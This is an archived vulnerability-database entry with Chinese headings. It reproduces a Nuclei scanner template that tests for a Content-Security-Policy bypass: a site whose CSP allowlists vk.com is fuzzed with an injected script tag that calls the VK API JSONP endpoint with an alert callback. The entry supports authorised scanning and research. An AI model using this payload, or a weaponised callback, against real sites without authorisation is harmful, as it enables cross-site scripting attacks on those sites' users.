---
title: 'vk-api-csp-bypass: Content-Security-Policy Bypass - VK API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: VK API
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/vk-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/fxLapn0dbmANOxYZgyDqjJj6Ws3YFHwGX4QD2HANHs1HMWiS9SKka46oLe0X8b_KAd1RdwvzSHLX6rV6wB7_Bii3ggE1iAHzBAKMjAau_A
references:
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ibm-api-csp-bypass.yaml
- https://nuclei-templates.com/vulnerability/dast/
---

# vk-api-csp-bypass: Content-Security-Policy Bypass - VK API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fxLapn0dbmANOxYZgyDqjJj6Ws3YFHwGX4QD2HANHs1HMWiS9SKka46oLe0X8b_KAd1RdwvzSHLX6rV6wB7_Bii3ggE1iAHzBAKMjAau_A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：VK API
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: vk-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - VK API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,vk-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "vk.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: vk_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.vk.com/method/wall.get?callback=alert(1337)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "vk_api_csp_xss == true"
# digest: 4a0a00473045022100a0873defaa5728fa96f43da1c5dc6b007d276cb8fc268ef3b119870064e767be02203303dedae898f544edc2eb6f70a59fb2eb9db036dc8f9d1a22121ba432709489:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vk-api-csp-bypass-content-security-policy-bypass-vk-api.yaml`](../../pocs/2025/2025_vk-api-csp-bypass-content-security-policy-bypass-vk-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/vk-api-csp-bypass.yaml
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ibm-api-csp-bypass.yaml
- https://nuclei-templates.com/vulnerability/dast/
